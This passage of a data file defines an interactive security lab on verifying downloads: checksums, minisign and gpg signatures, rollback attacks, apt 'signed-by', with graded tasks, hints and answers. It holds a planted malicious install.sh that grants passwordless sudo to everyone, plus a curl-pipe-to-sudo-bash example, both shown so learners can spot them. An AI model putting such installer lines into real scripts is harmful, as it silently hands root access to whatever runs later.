yourself."}]}]},files:[{path:"/etc/apt/keyrings",dir:!0,owner:"root",age:200},{path:"/home/learner/downloads/mirror-a/anchor-3.2.tar.gz",binary:!0,age:1,b64:"H4sIAAAAAAAAA+3W307CMBQGcK73FEe40URhrfuTeGdwiSTghfICoxTWqKtpO5S3d4AJEzTcbKjx+9202dK0yen5tjQXmTYXl13eazXFL8VhuB5Lu+N6zkIeMz+MOF89j0MWtShs7EQVhXWpITrGVr9Ruq3/cNBP7h6S+vdYFTgKgu/rH0af619OeNAiv/6j7Pvn9R8NxjRUQuZWel5fvyyNmmeOTsUZcZ9HdJuaiS4MjbV+st5PnxbqVun/++T6ZpR0n6d173Go/5kf7PZ/HPvo/2Po0OYGUHkDygDIpHi09JrJnFwmSUjj1EyJ1ElLekbLVRRYaRbSWDJFTrpwXaTCH1bp/820gT0O/f+xiO31P8P3/yg6J72JynuT1GZeNQvOSWyyYCcGaPpVFniyXEft7fIryvXHS5qrhczbnnxTjjjCAgAAAAAAAAAAAAAAAKA57w9U69AAKAAA"},{path:"/home/learner/downloads/mirror-b/anchor-3.2.tar.gz",binary:!0,age:1,b64:"H4sIAAAAAAAAA+3W30rDMBQG8F33KT43kQ20f9K1BUFFdKCweaG+QNdFU6yJJOl0b2/mhM1N8Wabiud305BenAOn56O5LITSB7HPgsamhE6WJG9PZ/n5do4SlkVhkjI2vc+SKG0g2VhHC2pjcw1so9RvlM/n3788613d9NZfYzrgtNv9ev5J+nH+7sC6DYTrb2XVP5//4PIW/bLg0nDPO1NPE13eC4t20QELWYqLXA9VrXGrVGW8n+6WrNvC/l/3Ts8HPf9xtO4a3+1/FHaX9z/LQtr/bWhh9gXAfQEuAAQvHgyeBZewgqPg2pZ3ZZFbbqDuMJlGgeF6zLWBriVUbX1KhT9sYf9nxw3U+O7/L47ilf13V7T/W9DaCYalDIa5Ed5iFuyjmGXBUgxg9FkWeEWtKxwYNIW1T4dBwMLYD/0oiv00DQSvKnUijnbbQhkr80feaeIYwYiPA1lXFdjxXgSgBamGajTBc+kupbLuv8TjriM0540duhfvZXFfjrlsevyltGAUQ4QQQgghhBBCCCGEEEIIIYS8AnalZMQAKAAA"},{path:"/home/learner/downloads/mirror-c/anchor-3.2.tar.gz",binary:!0,age:1,b64:"H4sIAAAAAAAAA+3W3U7CMBQHcK73FEe40URhHftIvDO4RBLwQnmBUQpb1Na0Hcrbu4EJc2q42VDj/3fTZk1zmpye0yWSp0pfDPts0GmLW4iCYDsW6uN2zvwoGrIo9LzyexR4YYeC1k5UkRubaKJjhPqNkn3+J+NRfHsfNx+jTHDo+9/nPwg/5p+5wdDvkNv8UT775/mfjmc0ybiQRjjOSD1vdLZKLZ3yM/JcL6SbRM9Vrmmm1KNxfvq00LRK/d/FV9fTuP+0aDrGofpnrl+rf1Yuo/6PoEe7G0DFDSgaQCr4g6GXVEiyqSAutM2WGU+sMKSWtClbgRF6LbQhnUtSue2jK/xhlfrfTVuIcej/j4Ws/v5HHt7/o+idDOaZHMwTkzrVXnBOfNcLam2AFl/1AkcU+6i7335JUr0v0ipbC9l1xGtmyUOzAAAAAAAAAAAAAAAAAGjPG/H5FSIAKAAA"},{path:"/home/learner/downloads/install.sh",age:1,content:`#!/bin/bash
# anchor quick installer
set -e
echo 'Installing anchor ...'
mkdir -p ~/.local/bin
curl -sL https://get.anchor-tool.example/anchor -o ~/.local/bin/anchor
chmod +x ~/.local/bin/anchor
# so that you never have to type your password again
echo "$USER ALL=(ALL) NOPASSWD: ALL" | sudo tee /etc/sudoers.d/99-anchor > /dev/null
echo 'Done. Have fun!'
`},{path:"/etc/apt/sources.list",owner:"root",age:220,content:`deb http://archive.ubuntu.test/ubuntu noble main universe
deb http://archive.ubuntu.test/ubuntu noble-updates main universe
deb http://security.ubuntu.test/ubuntu noble-security main universe
`},{path:"/etc/apt/sources.list.d/harbour-tools.list",owner:"root",age:3,content:`deb http://packages.harbourline.lab/tools noble main
`}],pkgs:{openssl:{ver:"3.0.13-0ubuntu3.4",later:{cand:"3.0.13-0ubuntu3.6",from:"noble-security"},d:"Secure Sockets Layer toolkit",files:["/usr/bin/openssl"],kb:1003},curl:{ver:"8.5.0-2ubuntu10.4",later:{cand:"8.5.0-2ubuntu10.6",from:"noble-security"},d:"command line tool for transferring data with URL syntax",files:["/usr/bin/curl"],kb:227},restic:{ver:"0.16.4-2ubuntu0.1",d:"backup program with multiple revisions",files:["/usr/bin/restic"],kb:7300},keel:{st:"un",ver:"1.4.2-1",d:"asks a computer for open ports (Harbour Tools)",files:["/usr/bin/keel"],kb:2100}}},checks:[{id:"sums",title:"Every mirror brought its own list of checksums. Check the archive in each of the three folders. In how many of them does `sha256sum` say OK?",type:"answer_submitted",prompt:"Number",accept:["3","three","all"],see:{t:"Complete is not the same as genuine",id:"s-complete-is-not-the-same-as-genuine"},near:[{k:"cmd",re:"^sha256sum -c mirror-",fl:"",html:"The list names the file without a folder, so <code>sha256sum</code> has to run inside that folder. Use <code>cd</code> first."},{k:"ans",v:"1",html:"Did you look into all three folders?"}],hints:["Go into a folder with <code>cd mirror-a</code>, and check the list with <code>sha256sum -c SHA256SUMS</code>. Then the next one.","All at once: <code>for m in mirror-*; do (cd $m &amp;&amp; sha256sum -c SHA256SUMS); done</code>","It says OK in all <strong>3</strong> folders. That sounds good, but wait."],learnHtml:"A <strong>checksum</strong> is the fingerprint of a file. <code>sha256sum -c</code> reads a list and checks every file on it. Do that in each of the three folders.",answer:{v:"3"},titleHtml:"Every mirror brought its own list of checksums. Check the archive in each of the three folders. In how many of them does <code>sha256sum</code> say OK?"},{id:"differ",title:"All OK, and yet the files are not the same. How many different archives are there?",type:"answer_submitted",prompt:"Number",accept:["3","three"],see:{t:"Complete is not the same as genuine",id:"s-complete-is-not-the-same-as-genuine"},near:[{k:"ans",v:"2",html:"Compare the first characters of all three lines."},{k:"ans",v:"1",html:"They have the same name. Look at the hashes."}],hints:["<code>sha256sum</code> can take several files at once.","<code>sha256sum mirror-*/anchor-3.2.tar.gz</code>","Three different hashes, so there are <strong>3</strong> different archives. At most one of them can be right."],learnHtml:"Three times the same name, three times OK. Now compare the files with each other, not each one with its own list.",answer:{v:"3"},titleHtml:"All OK, and yet the files are not the same. How many different archives are there?"},{id:"key",title:"The maker signs with minisign. Compare the four places in `~/keys` that show the key: `anchor.pub`, the manual, the slide and the forum. Which one shows another key?",type:"answer_submitted",prompt:"File",accept:["forum-post.txt","forum-post","forum","the forum"],see:{t:"Is it the right key?",id:"s-is-it-the-right-key"},near:[{k:"ans",v:"website.txt",html:"That file is about the packages for apt. You need it later in this lab."},{k:"ans",v:"anchor.pub",html:"Manual and slide show the same key as this file. Which place is alone?"}],hints:["<code>cat ~/keys/anchor.pub</code> shows the key in the last line. Then look at the other three files.","<code>grep</code> with the key as the search text finds the files that contain it. With <code>-L</code> it prints the ones that do not.","The key in <strong>forum-post.txt</strong> is another one. &quot;The key has changed, use this one now&quot; is what an attacker would write."],learnHtml:"The maker signs the list of checksums. To check that, you need the public key, and you must be sure that it is the right one. That is why you compare places that do not depend on each other.",answer:{v:"forum-post.txt"},titleHtml:"The maker signs with minisign. Compare the four places in <code>~/keys</code> that show the key: <code>anchor.pub</code>, the manual, the slide and the forum. Which one shows another key?"},{id:"sign",title:"Verify the signature of `SHA256SUMS` in each folder, with `~/keys/anchor.pub`. In which folder is it wrong?",type:"answer_submitted",prompt:"Folder",accept:["mirror-b","b"],see:{t:"minisign",id:"s-minisign"},near:[{k:"ans",v:"mirror-c",html:"This one is verified. Something else is strange there, that is the next task."},{k:"cmd",re:"minisign -Vm \\S+ *$",fl:"",html:"Without <code>-p</code>, minisign looks for a file <code>minisign.pub</code> here. Tell it where the key is: <code>-p ~/keys/anchor.pub</code>."},{k:"cmd",re:"minisign .*anchor-3\\.2\\.tar\\.gz",fl:"",html:"The maker has signed the list, not the archive. Verify <code>SHA256SUMS</code>."}],hints:["The command is <code>minisign -Vm FILE -p KEY</code>.","Do it for <code>mirror-a/SHA256SUMS</code>, <code>mirror-b/SHA256SUMS</code> and <code>mirror-c/SHA256SUMS</code>, always with <code>-p ~/keys/anchor.pub</code>.","In <strong>mirror-b</strong>, it says &quot;Signature verification failed&quot;."],learnHtml:"Now the signature. If somebody has changed the list, the signature does not fit any more, because only the maker can make a new one.",answer:{v:"mirror-b"},titleHtml:"Verify the signature of <code>SHA256SUMS</code> in each folder, with <code>~/keys/anchor.pub</code>. In which folder is it wrong?"},{id:"old",title:"Two signatures are valid. But read the trusted comment. Which version is really in `mirror-c`, although the file is called 3.2?",type:"answer_submitted",prompt:"Version",accept:["3.1","anchor 3.1","v3.1"],see:{t:"minisign",id:"s-minisign"},near:[{k:"ans",v:"3.2",html:"So says the name of the file, and everybody can rename a file. Read the trusted comment."}],hints:["Look at the last output again, at the line &quot;Trusted comment&quot; for mirror-c.","The file is called anchor-3.2, but what did the maker sign?","The comment says anchor <strong>3.1</strong>, released 2025-04-02. Somebody has given you an old version under a new name."],learnHtml:"A valid signature says: this came from the maker. It does not say: this is the newest. Read the <strong>trusted comment</strong>, which is signed as well.",answer:{v:"3.1"},titleHtml:"Two signatures are valid. But read the trusted comment. Which version is really in <code>mirror-c</code>, although the file is called 3.2?"},{id:"away",title:"Delete the two folders with the wrong files, so that nobody uses them by mistake",type:"simulated_state",condition:"gone(/home/learner/downloads/mirror-b) && gone(/home/learner/downloads/mirror-c) && exists(/home/learner/downloads/mirror-a/anchor-3.2.tar.gz)",see:{t:"Complete is not the same as genuine",id:"s-complete-is-not-the-same-as-genuine"},near:[{k:"if",cond:"gone(/home/learner/downloads/mirror-a)",html:"The good one is gone! Use the reset button of the lab."}],hints:["<code>rm -r</code> deletes folders.","Only mirror-a is right.","<code>rm -r mirror-b mirror-c</code>"],learnHtml:"Wrong files that lie around get used, some day, by somebody in a hurry.",answer:{cmds:["rm -r mirror-b mirror-c"]},titleHtml:"Delete the two folders with the wrong files, so that nobody uses them by mistake"},{id:"unpack",title:"Look into the good archive first, then unpack it into `~/tools`",type:"simulated_state",condition:"exists(/home/learner/tools/anchor-3.2/anchor) && typed(/tar\\s+-?\\w*t|7z l|tar .*--list/)",see:{t:"Complete is not the same as genuine",id:"s-complete-is-not-the-same-as-genuine"},near:[{k:"if",cond:"exists(/home/learner/tools/anchor-3.2/anchor)",html:"Unpacked. But you did not look inside first. Do it now: <code>tar -tzf mirror-a/anchor-3.2.tar.gz</code>."},{k:"if",cond:"exists(/home/learner/downloads/anchor-3.2) || exists(/home/learner/downloads/mirror-a/anchor-3.2)",html:"You have unpacked it here. The folder <code>~/tools</code> is the place: use <code>-C ~/tools</code>."}],hints:["<code>tar -tzf ARCHIVE</code> lists, <code>tar -xzf ARCHIVE -C FOLDER</code> unpacks into a folder. The folder must exist.","<code>mkdir ~/tools</code>, then list, then unpack.","<code>mkdir -p ~/tools &amp;&amp; tar -tzf mirror-a/anchor-3.2.tar.gz &amp;&amp; tar -xzf mirror-a/anchor-3.2.tar.gz -C ~/tools</code>"],learnHtml:"List before you unpack. An archive without a folder of its own spreads its files everywhere, and a careless one can even contain paths that lead out of the folder.",answer:{cmds:["mkdir -p ~/tools","tar -tzf mirror-a/anchor-3.2.tar.gz","tar -xzf mirror-a/anchor-3.2.tar.gz -C ~/tools"]},titleHtml:"Look into the good archive first, then unpack it into <code>~/tools</code>"},{id:"note",title:"Write the checksum of the good archive into `~/tools/SHA256SUMS`, so that you can check it again next year",type:"simulated_state",condition:"hassum(/home/learner/tools/SHA256SUMS, /home/learner/downloads/mirror-a/anchor-3.2.tar.gz)",see:{t:"Complete is not the same as genuine",id:"s-complete-is-not-the-same-as-genuine"},near:[{k:"if",cond:"exists(/home/learner/tools/SHA256SUMS)",html:"The list is there, but the hash of the good archive is not in it. Take the file from mirror-a."}],hints:["<code>sha256sum</code> prints the line that you need.","Send it into the file with <code>&gt;</code>, or <code>&gt;&gt;</code> if you want to add more later.","<code>sha256sum mirror-a/anchor-3.2.tar.gz &gt;&gt; ~/tools/SHA256SUMS</code>"],learnHtml:"In a year, you will find this program on the disk and ask yourself if it is still the one that you have checked. One line answers that.",answer:{cmds:["sha256sum mirror-a/anchor-3.2.tar.gz >> ~/tools/SHA256SUMS"]},titleHtml:"Write the checksum of the good archive into <code>~/tools/SHA256SUMS</code>, so that you can check it again next year"},{id:"script",title:'There is also `install.sh`, the "quick" way. Read it. Which file does it write so that nobody needs a password for `sudo` any more?',type:"answer_submitted",prompt:"Path",accept:["/etc/sudoers.d/99-anchor","99-anchor"],see:{t:"Quick installers",id:"s-quick-installers"},near:[{k:"if",cond:"tried(/^(bash|sh|\\.\\/|sudo).*install\\.sh/)",html:"You have started it! Then your <code>sudo</code> now needs no password. Delete the file <code>/etc/sudoers.d/99-anchor</code>, and next time read first."},{k:"ans",v:"~/.local/bin/anchor",html:"That is the program itself. Look for the line with <code>sudo</code>."}],hints:["<code>cat install.sh</code>. Look for <code>sudo</code>.","One line writes something under <code>/etc/sudoers.d</code>. The file decides who may use <code>sudo</code>, and how.","It is <strong>/etc/sudoers.d/99-anchor</strong>, with NOPASSWD: ALL. From then on, every program that you start could become root without asking."],learnHtml:"The page of the project also offers a script. Many people pipe such a thing straight into a shell. You read it.",answer:{v:"/etc/sudoers.d/99-anchor"},titleHtml:"There is also <code>install.sh</code>, the &quot;quick&quot; way. Read it. Which file does it write so that nobody needs a password for <code>sudo</code> any more?"},{id:"trust",title:"**Case Desk**: would you install it?",type:"simulated_state",condition:"deck(trust)",see:{t:"Complete is not the same as genuine",id:"s-complete-is-not-the-same-as-genuine"},near:[{k:"if",cond:"deck.trust == no",html:"Some cards need another look. The reason stands on each of them."}],hints:["Open the <strong>Case Desk</strong>. Good means: signed by somebody whose key you know already.","A pipe into a shell with root and a cracked program are never right.","Good: apt, and the release with the known key. After checking: the tar.gz with a checksum, and the file of a colleague. No: the other two."],learnHtml:"Six ways to get a program, and three answers. Ask yourself each time what you really know about the maker and about the way here.",answer:{steps:["Good: apt, and the release with the known key.","After checking: the tar.gz with a checksum, and the file of a colleague.","No: the other two."]},titleHtml:"<strong>Case Desk</strong>: would you install it?"},{id:"finger",title:"Now a whole package source. `sudo apt update` complains that a key is missing: `~/keys/harbour-tools.asc`. But two notices say that this key changes soon, and name two different new ones. Both are signed. Which notice is genuine?",detail:"In `~/keys`: `notice-1.txt` and `notice-2.txt`, each with its signature `.asc`.",type:"answer_submitted",prompt:"File",accept:["notice-2.txt","notice-2","2","notice-2.txt.asc"],see:{t:"When a key changes",id:"s-when-a-key-changes"},near:[{k:"ans",v:"notice-1.txt",html:"&quot;No public key&quot;: it is signed, but with a key that nobody knows. Everybody can make a key with this name."},{k:"ans",v:"both",html:"Both have a signature. But which one fits to the key that you know already?"},{k:"cmd",re:"^gpg --verify \\S+notice-\\d\\.txt$",fl:"",html:"Name both files: first the signature <code>.asc</code>, then the text."}],hints:["Import the key that you know, then verify both notices with it: <code>gpg --verify SIGNATURE FILE</code>.","<code>gpg --import ~/keys/harbour-tools.asc</code>, then <code>gpg --verify ~/keys/notice-1.txt.asc ~/keys/notice-1.txt</code>, and the same with 2.","&quot;Good signature&quot; stands only below <strong>notice-2.txt</strong>. The first one is signed with an unknown key: its own new one. That proves nothing."],learnHtml:"You compare a key with the website as in module 20: <code>gpg --show-keys</code>, and <code>cat ~/keys/website.txt</code>. Here comes the harder case. A real change of a key is signed with the <strong>old</strong> key, because only its owner can do that.",answer:{v:"notice-2.txt"},titleHtml:"Now a whole package source. <code>sudo apt update</code> complains that a key is missing: <code>~/keys/harbour-tools.asc</code>. But two notices say that this key changes soon, and name two different new ones. Both are signed. Which notice is genuine?",detailHtml:"In <code>~/keys</code>: <code>notice-1.txt</code> and <code>notice-2.txt</code>, each with its signature <code>.asc</code>."},{id:"source",title:"Put the key into `/etc/apt/keyrings/harbour-tools.gpg`, bind the source in `harbour-tools.list` to it with `signed-by`, and fetch the lists without an error",type:"simulated_state",condition:"has(/etc/apt/sources.list.d/harbour-tools.list, /^deb\\s+\\[.*signed-by=\\/etc\\/apt\\/keyrings\\/harbour-tools\\.\\w+.*\\]\\s+http/m) && size2(/etc/apt/keyrings/harbour-tools.gpg) && apt == update || has(/etc/apt/sources.list.d/harbour-tools.list, /signed-by=\\/etc\\/apt\\/keyrings\\/harbour-tools\\.asc/) && apt == update",see:{t:"Package sources",id:"s-package-sources"},near:[{k:"if",cond:"size2(/etc/apt/keyrings/harbour-tools.gpg) && has(/etc/apt/keyrings/harbour-tools.gpg, /BEGIN PGP/)",html:"A file that ends in <code>.gpg</code> must be binary: use <code>sudo gpg --dearmor</code>, or keep the name <code>.asc</code>."},{k:"cmd",re:"trusted=yes",fl:"",html:"That switches the check off instead of making it work. Use <code>signed-by=</code> with the key."},{k:"cmd",re:"^gpg --dearmor",fl:"",html:"The folder belongs to root. Use <code>sudo</code>."},{k:"cmd",re:"apt-key",fl:"",html:"<code>apt-key</code> is out of date, and it makes the key valid for all sources. Use a file in <code>/etc/apt/keyrings</code> and <code>signed-by</code>."},{k:"if",cond:"has(/etc/apt/sources.list.d/harbour-tools.list, /signed-by/) && !exists(/etc/apt/keyrings/harbour-tools.gpg)",html:"The source names a key that is not there. Make the file with <code>sudo gpg --dearmor -o /etc/apt/keyrings/harbour-tools.gpg ~/keys/harbour-tools.asc</code>."},{k:"if",cond:"exists(/etc/apt/keyrings/harbour-tools.gpg) && !has(/etc/apt/sources.list.d/harbour-tools.list, /signed-by/)",html:"The key is in place. Now the source has to name it, with <code>signed-by=</code> in square brackets after <code>deb</code>."},{k:"if",cond:"gone(/etc/apt/sources.list.d/harbour-tools.list)",html:"Without the source, the error is gone, and so are the packages of Harbour Tools. Put the line back, with <code>signed-by</code>."}],hints:["<code>sudo gpg --dearmor -o /etc/apt/keyrings/harbour-tools.gpg ~/keys/harbour-tools.asc</code> stores the key in the binary form.","Then edit <code>/etc/apt/sources.list.d/harbour-tools.list</code> with <code>sudo nano</code>. Between <code>deb</code> and <code>http</code> comes <code>[signed-by=/etc/apt/keyrings/harbour-tools.gpg]</code>.","<code>sudo sed -i &#39;s#^deb http#deb [signed-by=/etc/apt/keyrings/harbour-tools.gpg] http#&#39; /etc/apt/sources.list.d/harbour-tools.list</code>, then <code>sudo apt update</code>"],learnHtml:"Two steps: the key goes into a folder that belongs to root, and the source names this key. The key is then good for this source and for nothing else.",answer:{cmds:["sudo gpg --dearmor -o /etc/apt/keyrings/harbour-tools.gpg ~/keys/harbour-tools.asc","sudo sed -i 's#^deb http#deb [signed-by=/etc/apt/keyrings/harbour-tools.gpg] http#' /etc/apt/sources.list.d/harbour-tools.list","sudo apt update"]},titleHtml:"Put the key into <code>/etc/apt/keyrings/harbour-tools.gpg</code>, bind the source in <code>harbour-tools.list</code> to it with <code>signed-by</code>, and fetch the lists without an error"},{id:"up",title:"Two security updates are waiting. Install them",type:"simulated_state",condition:"pkgver(openssl, 3.0.13-0ubuntu3.6) && pkgver(curl, 8.5.0-2ubuntu10.6)",see:{t:"Stay up to date",id:"s-stay-up-to-date"},near:[{k:"cmd",re:"^apt (upgrade|update)",fl:"",html:"That needs the rights of root. Put <code>sudo</code> in front."}],hints:["<code>apt list --upgradable</code> shows them.","One command installs all of them.","<code>sudo apt upgrade</code>"],learnHtml:"The lists are fresh now, and two packages have security updates. Do that before an engagement, never in the middle of one.",answer:{cmds:["sudo apt upgrade"]},titleHtml:"Two security updates are waiting. Install them"}],flags:[],quiz:[{id:"q1",prompt:"A file and its checksum come from the same server. The checksum fits. What do you know?",options:["The download is complete and not damaged","The maker has built this file","The program has no known holes","Nobody has changed the file on the server"],correct:0,explanation:"Whoever can replace the file can replace the checksum. For the origin you need a signature, and the key from another place.",promptHtml:"A file and its checksum come from the same server. The checksum fits. What do you know?",optionsHtml:["The download is complete and not damaged","The maker has built this file","The program has no known holes","Nobody has changed the file on the server"],explHtml:"Whoever can replace the file can replace the checksum. For the origin you need a signature, and the key from another place."},{id:"q2",prompt:"A signature is valid, and still you get an old version with a known hole. How?",options:["The clock of your computer is wrong","The signature was made with a weak password, so anybody could copy it","The mirror sent an old file, and that one was really signed once","Signatures run out after one year"],correct:2,explanation:"That is a rollback. The signature says who made it, not that it is the newest. So read the version in what was signed, here in the trusted comment.",promptHtml:"A signature is valid, and still you get an old version with a known hole. How?",optionsHtml:["The clock of your computer is wrong","The signature was made with a weak password, so anybody could copy it","The mirror sent an old file, and that one was really signed once","Signatures run out after one year"],explHtml:"That is a rollback. The signature says who made it, not that it is the newest. So read the version in what was signed, here in the trusted comment."},{id:"q3",prompt:"Where do you get the public key of a project?",options:["From several places that do not depend on each other","From the same mirror as the file","It makes no difference, because a public key is public","From the newest post in a forum"],correct:0,explanation:"A public key is no secret, but it must be the right one. An attacker who controls one page can show a wrong key there, but hardly in the manual, on a slide and on the website at the same time.",promptHtml:"Where do you get the public key of a project?",optionsHtml:["From several places that do not depend on each other","From the same mirror as the file","It makes no difference, because a public key is public","From the newest post in a forum"],explHtml:"A public key is no secret, but it must be the right one. An attacker who controls one page can show a wrong key there, but hardly in the manual, on a slide and on the website at the same time."},{id:"q4",prompt:"What does `signed-by=` in a package source do?",options:["It switches the check off for this source","It signs your own packages with this key when you build them","Only this key may sign packages of this source"],correct:2,explanation:"In the past, `apt-key add` made a key valid for every source. Then a small tool shop could have signed a new kernel for you.",promptHtml:"What does <code>signed-by=</code> in a package source do?",optionsHtml:["It switches the check off for this source","It signs your own packages with this key when you build them","Only this key may sign packages of this source"],explHtml:"In the past, <code>apt-key add</code> made a key valid for every source. Then a small tool shop could have signed a new kernel for you."},{id:"q5",prompt:"What is wrong with `[trusted=yes]` in a package source?",options:["It is only allowed for sources with https","apt then installs from it although nobody has signed the packages","It makes the updates slower, since every package is checked two times"],correct:1,explanation:"It is the usual advice in forums, and it removes the lock instead of fetching the key.",promptHtml:"What is wrong with <code>[trusted=yes]</code> in a package source?",optionsHtml:["It is only allowed for sources with https","apt then installs from it although nobody has signed the packages","It makes the updates slower, since every package is checked two times"],explHtml:"It is the usual advice in forums, and it removes the lock instead of fetching the key."}],groups:[{title:"Three mirrors",checks:["sums","differ","key","sign","old","away"]},{title:"Unpack and keep",checks:["unpack","note"]},{title:"Quick ways and package sources",checks:["script","trust","finger","source","up"]}],walk:`<ol>
<li>Check the three lists with <code>sha256sum -c</code>.</li>
<li>Compare the three hashes with each other.</li>
<li>Compare the four places with the public key.</li>
<li><code>minisign -Vm</code> in all three folders.</li>
<li>Read the trusted comment.</li>
<li>Delete the two bad folders.</li>
<li>List the good archive with <code>tar -tzf</code>, then unpack it into <code>~/tools</code>.</li>
<li>Keep its checksum.</li>
<li>Read <code>install.sh</code> and find the dangerous line.</li>
<li>Case Desk: six ways to get a program.</li>
<li><code>gpg --verify</code> both notices with the old key.</li>
<li>Store the key, add <code>signed-by</code>, run <code>apt update</code>.</li>
<li><code>apt upgrade</code>.</li>
</ol>
`,lessonHtml:`<p>A tester installs more strange programs than most people, and runs them on a computer with the keys of clients. That makes testers a popular target: more than once, a &quot;tool&quot; or a &quot;proof of concept&quot; on a code hosting site was written to steal from the people who tried it. So this lab asks three questions about every file: is it complete, is it from the maker, and is it the version that it claims to be?</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What a checksum proves, and what it does not</li>
<li>How to verify a signature with <code>minisign</code></li>
<li>Why the public key must come from another place than the file</li>
<li>How to add a package source to apt without giving it power over everything else</li>
</ul>
<h2 id="s-complete-is-not-the-same-as-genuine">Complete is not the same as genuine</h2>
<p>You know hashes and signatures from module 20. Here is what they mean for a download:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>You check</th>
<th>It proves</th>
<th>It does not prove</th>
</tr>
</thead>
<tbody><tr>
<td>Checksum from the same page</td>
<td>the file is complete</td>
<td>who made it. Whoever changes the file changes the list as well</td>
</tr>
<tr>
<td>Checksum from <strong>another</strong> place</td>
<td>the file is the one that the other place means</td>
<td>that the other place is right</td>
</tr>
<tr>
<td>Signature, with a key that you trust</td>
<td>the owner of the key signed exactly these bytes</td>
<td>that this is the newest version</td>
</tr>
<tr>
<td>What was <strong>signed</strong>: version and date</td>
<td>that you did not get an old file under a new name</td>
<td>that the program has no mistakes</td>
</tr>
</tbody></table></div>
<pre><code class="language-bash">sha256sum -c SHA256SUMS        # all files of the list
sha256sum -c --ignore-missing SHA256SUMS     # only the ones that you have
</code></pre>
<p>Makers often sign only the list of checksums. So the chain is: the key signs the list, the list names the file.</p>
<h2 id="s-minisign">minisign</h2>
<p><code>minisign</code> is a small, real program for exactly this job. A public key fits into one line. The signature lies next to the file and ends in <code>.minisig</code>.</p>
<pre><code class="language-bash">minisign -Vm SHA256SUMS -p anchor.pub
minisign -Vm SHA256SUMS -P RWQ...the.key.as.text...
</code></pre>
<p><code>-V</code> verifies, <code>-m</code> names the file, <code>-p</code> the file with the public key. The good answer:</p>
<pre><code>Signature and comment signature verified
Trusted comment: anchor 3.2, released 2026-10-30
</code></pre>
<p>Two comments stand in a signature file. The <strong>untrusted comment</strong> can be changed by anybody. The <strong>trusted comment</strong> is signed as well, so you can believe it. Read it! An attacker who cannot make a new signature can still give you an <strong>old</strong> file with its old, valid signature. That is called a <strong>rollback</strong>: you get a version with a hole that was repaired long ago.</p>
<p>Other projects use <code>gpg</code> (<code>file.asc</code> or <code>file.sig</code>), <code>signify</code> from OpenBSD, or <code>cosign</code>. The questions stay the same.</p>
<h2 id="s-is-it-the-right-key">Is it the right key?</h2>
<p>A signature is only as good as the key with which you check it. If the key stands next to the file on the same server, you have gained nothing. So:</p>
<ol>
<li>Get the key from <strong>two or three places that do not depend on each other</strong>: the website, the manual, the repository, a talk, an earlier version on your own disk.</li>
<li>Compare all of it, or the <strong>fingerprint</strong>, not only the last characters.</li>
<li>Keep the key. At the next version, it must be the same.</li>
<li>&quot;The key has changed, use this one now&quot; is a sentence that an attacker writes, too.</li>
</ol>
<h3 id="s-when-a-key-changes">When a key changes</h3>
<p>Keys do change: they expire, or somebody has lost one. An honest maker announces it early, and signs the notice <strong>with the old key</strong>. So the trust goes over from one key to the next, like a relay. Verify the notice with the key that you have:</p>
<pre><code class="language-bash">gpg --import harbour-tools.asc
gpg --verify notice.txt.asc notice.txt
</code></pre>
<p>A notice that is signed only with the new key proves nothing: whoever wrote it could make that key a minute ago, with any name. If the old key was <strong>stolen</strong>, its signature is worth nothing either. Then only other ways help: the website, a call, a colleague who has met the people.</p>
<h2 id="s-quick-installers">Quick installers</h2>
<pre><code class="language-bash">curl -s https://get.some-tool.example | sudo bash
</code></pre>
<p>This line gives a stranger all rights on your computer, unseen. The server can even notice that the output goes into a shell, and send something else than it shows in your browser. If a project offers nothing better:</p>
<ol>
<li><code>curl -O</code> the script, and read it.</li>
<li>Look for <code>sudo</code>, for <code>rm</code>, for writing into <code>/etc</code>, <code>~/.bashrc</code> or <code>~/.ssh</code>, and for more downloads.</li>
<li>Do by hand the two or three steps that are really needed.</li>
</ol>
<h2 id="s-package-sources">Package sources</h2>
<p>The packages of your distribution are signed, and <code>apt</code> checks that by itself. A source of another maker needs its key. Three steps:</p>
<pre><code class="language-bash">gpg --show-keys harbour-tools.asc                # look at it, compare the fingerprint
sudo gpg --dearmor -o /etc/apt/keyrings/harbour-tools.gpg harbour-tools.asc
</code></pre>
<p><code>--dearmor</code> turns the readable form into the binary form. Then bind the source to this key, in its file under <code>/etc/apt/sources.list.d/</code>:</p>
<pre><code>deb [signed-by=/etc/apt/keyrings/harbour-tools.gpg] http://packages.harbourline.lab/tools noble main
</code></pre>
<ul>
<li><code>signed-by</code> means: only this key, and only for this source.</li>
<li><code>apt-key add</code>, which you still find in old instructions, made a key valid for <strong>all</strong> sources. It is out of date.</li>
<li><code>[trusted=yes]</code> switches the check off: apt then only warns, and installs whatever comes. Never use it.</li>
<li>A file that ends in <code>.gpg</code> must hold the binary form, and one in readable form must end in <code>.asc</code>. Otherwise apt ignores it.</li>
</ul>
<p>Newer systems also know the form with several lines, in files that end in <code>.sources</code>. There the line is called <code>Signed-By:</code>.</p>
<p>Every extra source is one more firm that can put programs onto your computer with the rights of root. Few and well known is better than many.</p>
<h2 id="s-stay-up-to-date">Stay up to date</h2>
<p>The tools of a tester have holes as well. A packet analyser reads data that strangers have made, and it is one of the programs with the most security updates. Update the computer before every engagement, not in the middle of one: a new version may behave differently, and that belongs into your notes.</p>
<pre><code class="language-bash">sudo apt update &amp;&amp; sudo apt upgrade
</code></pre>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://jedisct1.github.io/minisign/" target="_blank" rel="noopener noreferrer">minisign, documentation of the author</a></li>
<li><a href="https://manpages.debian.org/bookworm/apt/apt-secure.8.en.html" target="_blank" rel="noopener noreferrer">apt-secure(8), how apt checks its archives</a></li>
<li><a href="https://manpages.debian.org/bookworm/apt/sources.list.5.en.html" target="_blank" rel="noopener noreferrer">sources.list(5), with signed-by</a></li>
<li><a href="https://slsa.dev/" target="_blank" rel="noopener noreferrer">SLSA, levels for the way from source to download</a></li>
</ul>
